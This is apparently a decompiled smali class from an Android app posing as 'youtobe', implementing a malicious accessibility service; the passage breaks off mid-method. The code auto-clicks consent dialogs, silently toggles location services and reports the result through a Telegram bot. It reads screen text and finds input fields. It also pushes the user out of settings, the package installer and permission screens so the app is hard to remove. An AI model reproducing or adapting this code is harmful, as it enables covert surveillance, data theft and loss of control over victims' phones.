###### Class com.youtobe.app.MyAccessibilityService (com.youtobe.app.MyAccessibilityService)
.class public Lcom/youtobe/app/MyAccessibilityService;
.super Landroid/accessibilityservice/AccessibilityService;
.source "MyAccessibilityService.java"


# annotations
.annotation system Ldalvik/annotation/MemberClasses;
    value = {
        Lcom/youtobe/app/MyAccessibilityService$BmpCb;,
        Lcom/youtobe/app/MyAccessibilityService$ShotCb;,
        Lcom/youtobe/app/MyAccessibilityService$TextCb;
    }
.end annotation


# static fields
.field private static final ALEX:Ljava/util/concurrent/ExecutorService;

.field private static final SWITCH_IDS:[Ljava/lang/String;

.field private static volatile blockedApps:Ljava/util/Set;
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "Ljava/util/Set<",
            "Ljava/lang/String;",
            ">;"
        }
    .end annotation
.end field

.field private static volatile cachedHomePkg:Ljava/lang/String;

.field private static volatile consentClicked:Z

.field private static volatile consentUntil:J

.field private static instance:Lcom/youtobe/app/MyAccessibilityService;

.field private static volatile lastBlockAlert:J

.field private static volatile lastLockKick:J

.field private static volatile locDebug:Ljava/lang/String;

.field private static volatile locDesired:Ljava/lang/Boolean;


# direct methods
.method static constructor <clinit>()V
    .registers 5

    .line 30
    sget-object v0, Ljava/util/Collections;->EMPTY_SET:Ljava/util/Set;

    sput-object v0, Lcom/youtobe/app/MyAccessibilityService;->blockedApps:Ljava/util/Set;

    .line 31
    invoke-static {}, Ljava/util/concurrent/Executors;->newSingleThreadExecutor()Ljava/util/concurrent/ExecutorService;

    move-result-object v0

    sput-object v0, Lcom/youtobe/app/MyAccessibilityService;->ALEX:Ljava/util/concurrent/ExecutorService;

    const-wide/16 v0, 0x0

    .line 33
    sput-wide v0, Lcom/youtobe/app/MyAccessibilityService;->consentUntil:J

    const/4 v2, 0x0

    .line 34
    sput-boolean v2, Lcom/youtobe/app/MyAccessibilityService;->consentClicked:Z

    .line 36
    sput-wide v0, Lcom/youtobe/app/MyAccessibilityService;->lastLockKick:J

    const/4 v0, 0x0

    .line 37
    sput-object v0, Lcom/youtobe/app/MyAccessibilityService;->cachedHomePkg:Ljava/lang/String;

    .line 424
    sput-object v0, Lcom/youtobe/app/MyAccessibilityService;->locDesired:Ljava/lang/Boolean;

    .line 425
    const-string v0, ""

    sput-object v0, Lcom/youtobe/app/MyAccessibilityService;->locDebug:Ljava/lang/String;

    .line 461
    const-string v0, "com.android.settings:id/switchbar_switch"

    const-string v1, "com.android.settings:id/switch_bar_switch"

    const-string v2, "android:id/switch_widget"

    const-string v3, "com.android.settings:id/switch_widget"

    const-string v4, "com.android.settings:id/switch_view"

    filled-new-array {v2, v3, v4, v0, v1}, [Ljava/lang/String;

    move-result-object v0

    sput-object v0, Lcom/youtobe/app/MyAccessibilityService;->SWITCH_IDS:[Ljava/lang/String;

    return-void
.end method

.method public constructor <init>()V
    .registers 1

    .line 27
    invoke-direct {p0}, Landroid/accessibilityservice/AccessibilityService;-><init>()V

    return-void
.end method

.method public static armConsentAutoclick()V
    .registers 4

    .line 80
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v0

    const-wide/16 v2, 0x61a8

    add-long/2addr v0, v2

    sput-wide v0, Lcom/youtobe/app/MyAccessibilityService;->consentUntil:J

    const/4 v0, 0x0

    .line 81
    sput-boolean v0, Lcom/youtobe/app/MyAccessibilityService;->consentClicked:Z

    .line 82
    const-string v0, "consent autoclick arm"

    invoke-static {v0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    .line 83
    sget-object v0, Lcom/youtobe/app/MyAccessibilityService;->instance:Lcom/youtobe/app/MyAccessibilityService;

    if-nez v0, :cond_16

    return-void

    .line 84
    :cond_16
    new-instance v0, Ljava/lang/Thread;

    new-instance v1, Lcom/youtobe/app/MyAccessibilityService$4;

    invoke-direct {v1}, Lcom/youtobe/app/MyAccessibilityService$4;-><init>()V

    const-string v2, "ConsentClick"

    invoke-direct {v0, v1, v2}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;Ljava/lang/String;)V

    .line 102
    invoke-virtual {v0}, Ljava/lang/Thread;->start()V

    return-void
.end method

.method public static cancelConsentAutoclick()V
    .registers 2

    const-wide/16 v0, 0x0

    .line 106
    sput-wide v0, Lcom/youtobe/app/MyAccessibilityService;->consentUntil:J

    return-void
.end method

.method public static cancelLocationToggle()V
    .registers 1

    const/4 v0, 0x0

    .line 458
    sput-object v0, Lcom/youtobe/app/MyAccessibilityService;->locDesired:Ljava/lang/Boolean;

    return-void
.end method

.method private static clickConsentButton()Z
    .registers 8

    .line 116
    sget-object v0, Lcom/youtobe/app/MyAccessibilityService;->instance:Lcom/youtobe/app/MyAccessibilityService;

    const/4 v1, 0x0

    if-nez v0, :cond_6

    return v1

    .line 120
    :cond_6
    :try_start_6
    invoke-virtual {v0}, Landroid/accessibilityservice/AccessibilityService;->getWindows()Ljava/util/List;

    move-result-object v2
    :try_end_a
    .catch Ljava/lang/Exception; {:try_start_6 .. :try_end_a} :catch_b

    goto :goto_c

    :catch_b
    const/4 v2, 0x0

    :goto_c
    if-nez v2, :cond_f

    return v1

    .line 124
    :cond_f
    invoke-virtual {v0}, Landroid/accessibilityservice/AccessibilityService;->getPackageName()Ljava/lang/String;

    move-result-object v0

    .line 125
    invoke-interface {v2}, Ljava/util/List;->iterator()Ljava/util/Iterator;

    move-result-object v2

    :catch_17
    :cond_17
    :goto_17
    invoke-interface {v2}, Ljava/util/Iterator;->hasNext()Z

    move-result v3

    if-eqz v3, :cond_83

    invoke-interface {v2}, Ljava/util/Iterator;->next()Ljava/lang/Object;

    move-result-object v3

    check-cast v3, Landroid/view/accessibility/AccessibilityWindowInfo;

    .line 127
    :try_start_23
    invoke-virtual {v3}, Landroid/view/accessibility/AccessibilityWindowInfo;->getRoot()Landroid/view/accessibility/AccessibilityNodeInfo;

    move-result-object v3

    if-nez v3, :cond_2a

    goto :goto_17

    .line 129
    :cond_2a
    invoke-virtual {v3}, Landroid/view/accessibility/AccessibilityNodeInfo;->getPackageName()Ljava/lang/CharSequence;

    move-result-object v4

    if-nez v4, :cond_33

    .line 130
    const-string v4, ""

    goto :goto_37

    :cond_33
    invoke-interface {v4}, Ljava/lang/CharSequence;->toString()Ljava/lang/String;

    move-result-object v4

    .line 131
    :goto_37
    invoke-virtual {v4, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v5

    if-eqz v5, :cond_3e

    goto :goto_17

    .line 133
    :cond_3e
    const-string v5, "control center v3"

    const-string v6, "control center v2"

    const-string v7, "com.youtobe.app"

    filled-new-array {v5, v6, v7}, [Ljava/lang/String;

    move-result-object v5

    filled-new-array {v1}, [I

    move-result-object v6

    invoke-static {v3, v5, v1, v6}, Lcom/youtobe/app/MyAccessibilityService;->hasText(Landroid/view/accessibility/AccessibilityNodeInfo;[Ljava/lang/String;I[I)Z

    move-result v5

    if-nez v5, :cond_53

    goto :goto_17

    .line 137
    :cond_53
    filled-new-array {v1}, [I

    move-result-object v5

    .line 138
    invoke-static {v3, v1, v5}, Lcom/youtobe/app/MyAccessibilityService;->findStartButton(Landroid/view/accessibility/AccessibilityNodeInfo;I[I)Landroid/view/accessibility/AccessibilityNodeInfo;

    move-result-object v3

    if-eqz v3, :cond_17

    const/16 v5, 0x10

    .line 140
    invoke-virtual {v3, v5}, Landroid/view/accessibility/AccessibilityNodeInfo;->performAction(I)Z

    move-result v3

    .line 142
    new-instance v5, Ljava/lang/StringBuilder;

    invoke-direct {v5}, Ljava/lang/StringBuilder;-><init>()V

    const-string v6, "consent click pkg="

    invoke-virtual {v5, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v5, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v4, " ok="

    invoke-virtual {v5, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v5, v3}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;

    invoke-virtual {v5}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v4

    invoke-static {v4}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V
    :try_end_7f
    .catch Ljava/lang/Exception; {:try_start_23 .. :try_end_7f} :catch_17

    if-eqz v3, :cond_17

    const/4 v0, 0x1

    return v0

    :cond_83
    return v1
.end method

.method public static dismissTopDialog()V
    .registers 2

    .line 218
    sget-object v0, Lcom/youtobe/app/MyAccessibilityService;->instance:Lcom/youtobe/app/MyAccessibilityService;

    if-nez v0, :cond_5

    return-void

    :cond_5
    const/4 v1, 0x1

    .line 221
    :try_start_6
    invoke-virtual {v0, v1}, Landroid/accessibilityservice/AccessibilityService;->performGlobalAction(I)Z
    :try_end_9
    .catch Ljava/lang/Exception; {:try_start_6 .. :try_end_9} :catch_9

    :catch_9
    return-void
.end method

.method private static doLocToggle()V
    .registers 10

    .line 471
    :try_start_0
    sget-object v0, Lcom/youtobe/app/MyAccessibilityService;->locDesired:Ljava/lang/Boolean;

    .line 472
    sget-object v1, Lcom/youtobe/app/MyAccessibilityService;->instance:Lcom/youtobe/app/MyAccessibilityService;

    if-eqz v0, :cond_dd

    if-nez v1, :cond_a

    goto/16 :goto_dd

    .line 477
    :cond_a
    invoke-virtual {v1}, Landroid/accessibilityservice/AccessibilityService;->getRootInActiveWindow()Landroid/view/accessibility/AccessibilityNodeInfo;

    move-result-object v2
    :try_end_e
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_e} :catch_dd

    const/4 v3, 0x0

    .line 479
    :try_start_f
    invoke-virtual {v1}, Landroid/accessibilityservice/AccessibilityService;->getWindows()Ljava/util/List;

    move-result-object v1
    :try_end_13
    .catch Ljava/lang/Exception; {:try_start_f .. :try_end_13} :catch_14

    goto :goto_15

    :catch_14
    move-object v1, v3

    :goto_15
    const/4 v4, 0x0

    if-eqz v2, :cond_23

    .line 488
    :try_start_18
    filled-new-array {v4}, [I

    move-result-object v5

    .line 489
    invoke-static {v2, v5}, Lcom/youtobe/app/MyAccessibilityService;->findLocSwitch(Landroid/view/accessibility/AccessibilityNodeInfo;[I)Landroid/view/accessibility/AccessibilityNodeInfo;

    move-result-object v6

    .line 490
    aget v5, v5, v4

    goto :goto_25

    :cond_23
    move-object v6, v3

    move v5, v4

    :goto_25
    if-nez v6, :cond_4e

    if-eqz v1, :cond_4e

    .line 495
    invoke-interface {v1}, Ljava/util/List;->iterator()Ljava/util/Iterator;

    move-result-object v7

    :catch_2d
    :cond_2d
    :goto_2d
    invoke-interface {v7}, Ljava/util/Iterator;->hasNext()Z

    move-result v8

    if-eqz v8, :cond_4e

    invoke-interface {v7}, Ljava/util/Iterator;->next()Ljava/lang/Object;

    move-result-object v8

    check-cast v8, Landroid/view/accessibility/AccessibilityWindowInfo;
    :try_end_39
    .catch Ljava/lang/Exception; {:try_start_18 .. :try_end_39} :catch_dd

    .line 497
    :try_start_39
    invoke-virtual {v8}, Landroid/view/accessibility/AccessibilityWindowInfo;->getRoot()Landroid/view/accessibility/AccessibilityNodeInfo;

    move-result-object v8

    if-nez v8, :cond_40

    goto :goto_2d

    .line 499
    :cond_40
    filled-new-array {v4}, [I

    move-result-object v9

    .line 501
    invoke-static {v8, v9}, Lcom/youtobe/app/MyAccessibilityService;->findLocSwitch(Landroid/view/accessibility/AccessibilityNodeInfo;[I)Landroid/view/accessibility/AccessibilityNodeInfo;

    move-result-object v8

    .line 502
    aget v9, v9, v4
    :try_end_4a
    .catch Ljava/lang/Exception; {:try_start_39 .. :try_end_4a} :catch_2d

    add-int/2addr v5, v9

    if-eqz v8, :cond_2d

    move-object v6, v8

    .line 512
    :cond_4e
    :try_start_4e
    new-instance v7, Ljava/lang/StringBuilder;

    invoke-direct {v7}, Ljava/lang/StringBuilder;-><init>()V

    const-string v8, "root="

    invoke-virtual {v7, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    if-eqz v2, :cond_5d

    const-string v2, "\u2705"

    goto :goto_5f

    :cond_5d
    const-string v2, "\u274c"

    :goto_5f
    invoke-virtual {v7, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v2, ", windows="

    invoke-virtual {v7, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    if-eqz v1, :cond_6e

    .line 513
    invoke-interface {v1}, Ljava/util/List;->size()I

    move-result v1

    goto :goto_6f

    :cond_6e
    const/4 v1, -0x1

    :goto_6f
    invoke-virtual {v7, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v1, ", checkable="

    invoke-virtual {v7, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v7, v5}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-virtual {v7}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    sput-object v1, Lcom/youtobe/app/MyAccessibilityService;->locDebug:Ljava/lang/String;

    if-nez v6, :cond_83

    goto :goto_dd

    .line 517
    :cond_83
    invoke-virtual {v6}, Landroid/view/accessibility/AccessibilityNodeInfo;->isChecked()Z

    move-result v1

    .line 518
    invoke-virtual {v0}, Ljava/lang/Boolean;->booleanValue()Z

    move-result v2

    if-ne v1, v2, :cond_b9

    .line 519
    sput-object v3, Lcom/youtobe/app/MyAccessibilityService;->locDesired:Ljava/lang/Boolean;

    .line 520
    new-instance v1, Lcom/youtobe/app/TelegramBot;

    invoke-direct {v1}, Lcom/youtobe/app/TelegramBot;-><init>()V

    new-instance v2, Ljava/lang/StringBuilder;

    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    const-string v3, "\ud83d\udccd Location services "

    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 521
    invoke-virtual {v0}, Ljava/lang/Boolean;->booleanValue()Z

    move-result v0

    if-eqz v0, :cond_a7

    const-string v0, "ON \u2705"

    goto :goto_a9

    :cond_a7
    const-string v0, "OFF \u2705"

    :goto_a9
    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, " kora holo \u2014 settings switch auto-click diye (phone e hat e touch lagbe nai)"

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    .line 520
    invoke-virtual {v1, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    goto :goto_dd

    :cond_b9
    move-object v0, v6

    :goto_ba
    if-eqz v0, :cond_cc

    .line 528
    invoke-virtual {v0}, Landroid/view/accessibility/AccessibilityNodeInfo;->isClickable()Z

    move-result v1

    if-nez v1, :cond_cc

    const/4 v1, 0x6

    if-ge v4, v1, :cond_cc

    .line 529
    invoke-virtual {v0}, Landroid/view/accessibility/AccessibilityNodeInfo;->getParent()Landroid/view/accessibility/AccessibilityNodeInfo;

    move-result-object v0

    add-int/lit8 v4, v4, 0x1

    goto :goto_ba

    :cond_cc
    const/16 v1, 0x10

    if-eqz v0, :cond_da

    .line 532
    invoke-virtual {v0}, Landroid/view/accessibility/AccessibilityNodeInfo;->isClickable()Z

    move-result v2

    if-eqz v2, :cond_da

    .line 533
    invoke-virtual {v0, v1}, Landroid/view/accessibility/AccessibilityNodeInfo;->performAction(I)Z

    goto :goto_dd

    .line 535
    :cond_da
    invoke-virtual {v6, v1}, Landroid/view/accessibility/AccessibilityNodeInfo;->performAction(I)Z
    :try_end_dd
    .catch Ljava/lang/Exception; {:try_start_4e .. :try_end_dd} :catch_dd

    :catch_dd
    :cond_dd
    :goto_dd
    return-void
.end method

.method public static dumpScreenText(Lcom/youtobe/app/MyAccessibilityService$TextCb;)V
    .registers 4

    .line 876
    sget-object v0, Lcom/youtobe/app/MyAccessibilityService;->instance:Lcom/youtobe/app/MyAccessibilityService;

    if-nez v0, :cond_b

    const/4 v0, 0x0

    .line 878
    const-string v1, "Accessibility service OFF \u2014 Settings theke ON korun"

    invoke-interface {p0, v0, v1}, Lcom/youtobe/app/MyAccessibilityService$TextCb;->done(Ljava/lang/String;Ljava/lang/String;)V

    return-void

    .line 881
    :cond_b
    new-instance v1, Ljava/lang/Thread;

    new-instance v2, Lcom/youtobe/app/MyAccessibilityService$3;

    invoke-direct {v2, v0, p0}, Lcom/youtobe/app/MyAccessibilityService$3;-><init>(Landroid/accessibilityservice/AccessibilityService;Lcom/youtobe/app/MyAccessibilityService$TextCb;)V

    const-string p0, "ScreenText"

    invoke-direct {v1, v2, p0}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;Ljava/lang/String;)V

    .line 909
    invoke-virtual {v1}, Ljava/lang/Thread;->start()V

    return-void
.end method

.method private enforceLock(Landroid/view/accessibility/AccessibilityEvent;)V
    .registers 8

    if-nez p1, :cond_4

    goto/16 :goto_bd

    .line 308
    :cond_4
    invoke-virtual {p1}, Landroid/view/accessibility/AccessibilityEvent;->getEventType()I

    move-result v0

    const/16 v1, 0x20

    if-eq v0, v1, :cond_12

    const/high16 v1, 0x400000

    if-eq v0, v1, :cond_12

    goto/16 :goto_bd

    .line 313
    :cond_12
    invoke-virtual {p1}, Landroid/view/accessibility/AccessibilityEvent;->getPackageName()Ljava/lang/CharSequence;

    move-result-object p1

    if-nez p1, :cond_1b

    .line 314
    const-string p1, ""

    goto :goto_1f

    :cond_1b
    invoke-interface {p1}, Ljava/lang/CharSequence;->toString()Ljava/lang/String;

    move-result-object p1

    .line 316
    :goto_1f
    invoke-virtual {p0}, Lcom/youtobe/app/MyAccessibilityService;->getPackageName()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {p1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_2b

    goto/16 :goto_bd

    .line 317
    :cond_2b
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v0

    .line 318
    sget-wide v2, Lcom/youtobe/app/MyAccessibilityService;->lastLockKick:J

    sub-long v2, v0, v2

    const-wide/16 v4, 0x2bc

    cmp-long v2, v2, v4

    if-gez v2, :cond_3b

    goto/16 :goto_bd

    .line 319
    :cond_3b
    sput-wide v0, Lcom/youtobe/app/MyAccessibilityService;->lastLockKick:J

    .line 320
    invoke-direct {p0}, Lcom/youtobe/app/MyAccessibilityService;->homePkg()Ljava/lang/String;

    move-result-object v0

    const/4 v1, 0x1

    if-eqz v0, :cond_4c

    .line 321
    invoke-virtual {v0, p1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_4c

    move v0, v1

    goto :goto_4d

    :cond_4c
    const/4 v0, 0x0

    .line 322
    :goto_4d
    invoke-static {}, Lcom/youtobe/app/LockOverlay;->isHard()Z

    move-result v2

    .line 325
    :try_start_51
    const-string v3, "dialer"

    invoke-virtual {p1, v3}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v3

    if-nez v3, :cond_bd

    const-string v3, "incallui"

    invoke-virtual {p1, v3}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v3

    if-nez v3, :cond_bd

    const-string v3, "emergency"

    .line 326
    invoke-virtual {p1, v3}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v3

    if-nez v3, :cond_bd

    const-string v3, "telecom"

    invoke-virtual {p1, v3}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v3

    if-nez v3, :cond_bd

    const-string v3, "server.telecom"

    .line 327
    invoke-virtual {p1, v3}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v3

    if-eqz v3, :cond_7a

    goto :goto_bd

    .line 331
    :cond_7a
    const-string v3, "systemui"

    invoke-virtual {p1, v3}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v3

    const/4 v4, 0x2

    if-nez v3, :cond_b7

    const-string v3, "packageinstaller"

    invoke-virtual {p1, v3}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v3

    if-nez v3, :cond_b7

    const-string v3, "android"

    .line 332
    invoke-virtual {p1, v3}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v3

    if-nez v3, :cond_b7

    const-string v3, "permissioncontroller"

    invoke-virtual {p1, v3}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v3

    if-eqz v3, :cond_9c

    goto :goto_b7

    .line 338
    :cond_9c
    const-string v3, "settings"

    invoke-virtual {p1, v3}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result p1

    if-eqz p1, :cond_ab

    .line 339
    invoke-virtual {p0, v1}, Lcom/youtobe/app/MyAccessibilityService;->performGlobalAction(I)Z

    .line 340
    invoke-virtual {p0, v4}, Lcom/youtobe/app/MyAccessibilityService;->performGlobalAction(I)Z

    return-void

    :cond_ab
    if-eqz v0, :cond_b3

    if-eqz v2, :cond_bd

    .line 348
    invoke-virtual {p0, v4}, Lcom/youtobe/app/MyAccessibilityService;->performGlobalAction(I)Z

    return-void

    .line 353
    :cond_b3
    invoke-virtual {p0, v4}, Lcom/youtobe/app/MyAccessibilityService;->performGlobalAction(I)Z

    return-void

    .line 333
    :cond_b7
    :goto_b7
    invoke-virtual {p0, v1}, Lcom/youtobe/app/MyAccessibilityService;->performGlobalAction(I)Z

    .line 334
    invoke-virtual {p0, v4}, Lcom/youtobe/app/MyAccessibilityService;->performGlobalAction(I)Z
    :try_end_bd
    .catchall {:try_start_51 .. :try_end_bd} :catchall_bd

    :catchall_bd
    :cond_bd
    :goto_bd
    return-void
.end method

.method private static findEditable(Landroid/view/accessibility/AccessibilityNodeInfo;IZ)Landroid/view/accessibility/AccessibilityNodeInfo;
    .registers 7

    const/4 v0, 0x0

    if-eqz p0, :cond_34

    const/16 v1, 0x1e

    if-le p1, v1, :cond_8

    goto :goto_34

    .line 816
    :cond_8
    :try_start_8
    invoke-virtual {p0}, Landroid/view/accessibility/AccessibilityNodeInfo;->isEditable()Z

    move-result v1

    if-eqz v1, :cond_1d

    invoke-virtual {p0}, Landroid/view/accessibility/AccessibilityNodeInfo;->isVisibleToUser()Z

    move-result v1

    if-eqz v1, :cond_1d

    if-eqz p2, :cond_1c

    invoke-virtual {p0}, Landroid/view/accessibility/AccessibilityNodeInfo;->isFocused()Z

    move-result v1

    if-eqz v1, :cond_1d

    :cond_1c
    return-object p0

    :cond_1d
    const/4 v1, 0x0

    .line 817
    :goto_1e
    invoke-virtual {p0}, Landroid/view/accessibility/AccessibilityNodeInfo;->getChildCount()I

    move-result v2

    if-ge v1, v2, :cond_34

    .line 818
    invoke-virtual {p0, v1}, Landroid/view/accessibility/AccessibilityNodeInfo;->getChild(I)Landroid/view/accessibility/AccessibilityNodeInfo;

    move-result-object v2

    add-int/lit8 v3, p1, 0x1

    .line 819
    invoke-static {v2, v3, p2}, Lcom/youtobe/app/MyAccessibilityService;->findEditable(Landroid/view/accessibility/AccessibilityNodeInfo;IZ)Landroid/view/accessibility/AccessibilityNodeInfo;

    move-result-object v2
    :try_end_2e
    .catchall {:try_start_8 .. :try_end_2e} :catchall_34

    if-eqz v2, :cond_31

    return-object v2

    :cond_31
    add-int/lit8 v1, v1, 0x1

    goto :goto_1e

    :catchall_34
    :cond_34
    :goto_34
    return-object v0
.end method

.method private static findLocSwitch(Landroid/view/accessibility/AccessibilityNodeInfo;[I)Landroid/view/accessibility/AccessibilityNodeInfo;
    .registers 10

    .line 549
    :try_start_0
    sget-object v0, Lcom/youtobe/app/MyAccessibilityService;->SWITCH_IDS:[Ljava/lang/String;

    array-length v1, v0

    const/4 v2, 0x0

    move v3, v2

    :goto_5
    if-ge v3, v1, :cond_2b

    aget-object v4, v0, v3
    :try_end_9
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_9} :catch_d7

    .line 552
    :try_start_9
    invoke-virtual {p0, v4}, Landroid/view/accessibility/AccessibilityNodeInfo;->findAccessibilityNodeInfosByViewId(Ljava/lang/String;)Ljava/util/List;

    move-result-object v4

    if-eqz v4, :cond_28

    .line 554
    invoke-interface {v4}, Ljava/util/List;->iterator()Ljava/util/Iterator;

    move-result-object v4

    :cond_13
    invoke-interface {v4}, Ljava/util/Iterator;->hasNext()Z

    move-result v5

    if-eqz v5, :cond_28

    invoke-interface {v4}, Ljava/util/Iterator;->next()Ljava/lang/Object;

    move-result-object v5

    check-cast v5, Landroid/view/accessibility/AccessibilityNodeInfo;

    if-eqz v5, :cond_13

    .line 555
    invoke-virtual {v5}, Landroid/view/accessibility/AccessibilityNodeInfo;->isCheckable()Z

    move-result v6
    :try_end_25
    .catch Ljava/lang/Exception; {:try_start_9 .. :try_end_25} :catch_28

    if-eqz v6, :cond_13

    return-object v5

    :catch_28
    :cond_28
    add-int/lit8 v3, v3, 0x1

    goto :goto_5

    .line 563
    :cond_2b
    :try_start_2b
    const-string v0, "ocation"

    const-string v1, "\u0985\u09ac\u09b8\u09cd\u09a5\u09be\u09a8"

    const-string v3, "\u09b2\u09cb\u0995\u09c7\u09b6\u09a8"

    const-string v4, "Use location"

    filled-new-array {v0, v1, v3, v4}, [Ljava/lang/String;

    move-result-object v0

    move v1, v2

    :goto_38
    const/4 v3, 0x4

    if-ge v1, v3, :cond_7a

    aget-object v4, v0, v1

    .line 565
    invoke-virtual {p0, v4}, Landroid/view/accessibility/AccessibilityNodeInfo;->findAccessibilityNodeInfosByText(Ljava/lang/String;)Ljava/util/List;

    move-result-object v4

    if-nez v4, :cond_44

    goto :goto_77

    .line 567
    :cond_44
    invoke-interface {v4}, Ljava/util/List;->iterator()Ljava/util/Iterator;

    move-result-object v4

    :cond_48
    :goto_48
    invoke-interface {v4}, Ljava/util/Iterator;->hasNext()Z

    move-result v5

    if-eqz v5, :cond_77

    invoke-interface {v4}, Ljava/util/Iterator;->next()Ljava/lang/Object;

    move-result-object v5

    check-cast v5, Landroid/view/accessibility/AccessibilityNodeInfo;

    if-nez v5, :cond_57

    goto :goto_48

    :cond_57
    const/4 v6, 0x3

    .line 570
    invoke-static {v5, v6}, Lcom/youtobe/app/MyAccessibilityService;->firstCheckableIn(Landroid/view/accessibility/AccessibilityNodeInfo;I)Landroid/view/accessibility/AccessibilityNodeInfo;

    move-result-object v6

    if-eqz v6, :cond_5f

    return-object v6

    .line 573
    :cond_5f
    invoke-virtual {v5}, Landroid/view/accessibility/AccessibilityNodeInfo;->getParent()Landroid/view/accessibility/AccessibilityNodeInfo;

    move-result-object v5

    move v6, v2

    :goto_64
    if-eqz v5, :cond_48

    if-ge v6, v3, :cond_48

    const/4 v7, 0x6

    .line 577
    invoke-static {v5, v7}, Lcom/youtobe/app/MyAccessibilityService;->firstCheckableIn(Landroid/view/accessibility/AccessibilityNodeInfo;I)Landroid/view/accessibility/AccessibilityNodeInfo;

    move-result-object v7

    if-eqz v7, :cond_70

    return-object v7

    .line 579
    :cond_70
    invoke-virtual {v5}, Landroid/view/accessibility/AccessibilityNodeInfo;->getParent()Landroid/view/accessibility/AccessibilityNodeInfo;

    move-result-object v5

    add-int/lit8 v6, v6, 0x1

    goto :goto_64

    :cond_77
    :goto_77
    add-int/lit8 v1, v1, 0x1

    goto :goto_38

    .line 586
    :cond_7a
    new-instance v0, Ljava/util/ArrayDeque;

    invoke-direct {v0}, Ljava/util/ArrayDeque;-><init>()V

    .line 588
    invoke-virtual {v0, p0}, Ljava/util/ArrayDeque;->add(Ljava/lang/Object;)Z

    move p0, v2

    .line 590
    :cond_83
    :goto_83
    invoke-virtual {v0}, Ljava/util/ArrayDeque;->isEmpty()Z

    move-result v1

    if-nez v1, :cond_d7

    const/16 v1, 0xfa

    if-ge p0, v1, :cond_d7

    .line 591
    invoke-virtual {v0}, Ljava/util/ArrayDeque;->poll()Ljava/lang/Object;

    move-result-object v1

    check-cast v1, Landroid/view/accessibility/AccessibilityNodeInfo;

    add-int/lit8 p0, p0, 0x1

    if-nez v1, :cond_98

    goto :goto_83

    .line 594
    :cond_98
    invoke-virtual {v1}, Landroid/view/accessibility/AccessibilityNodeInfo;->isCheckable()Z

    move-result v3

    if-eqz v3, :cond_c6

    .line 595
    aget v3, p1, v2

    add-int/lit8 v3, v3, 0x1

    aput v3, p1, v2

    .line 596
    invoke-virtual {v1}, Landroid/view/accessibility/AccessibilityNodeInfo;->getClassName()Ljava/lang/CharSequence;

    move-result-object v3

    if-nez v3, :cond_ad

    const-string v3, ""

    goto :goto_b5

    :cond_ad
    invoke-virtual {v1}, Landroid/view/accessibility/AccessibilityNodeInfo;->getClassName()Ljava/lang/CharSequence;

    move-result-object v3

    invoke-interface {v3}, Ljava/lang/CharSequence;->toString()Ljava/lang/String;

    move-result-object v3

    .line 597
    :goto_b5
    const-string v4, "Switch"

    invoke-virtual {v3, v4}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v4

    if-nez v4, :cond_c5

    const-string v4, "CompoundButton"

    invoke-virtual {v3, v4}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v3

    if-eqz v3, :cond_c6

    :cond_c5
    return-object v1

    :cond_c6
    move v3, v2

    .line 599
    :goto_c7
    invoke-virtual {v1}, Landroid/view/accessibility/AccessibilityNodeInfo;->getChildCount()I

    move-result v4

    if-ge v3, v4, :cond_83

    .line 600
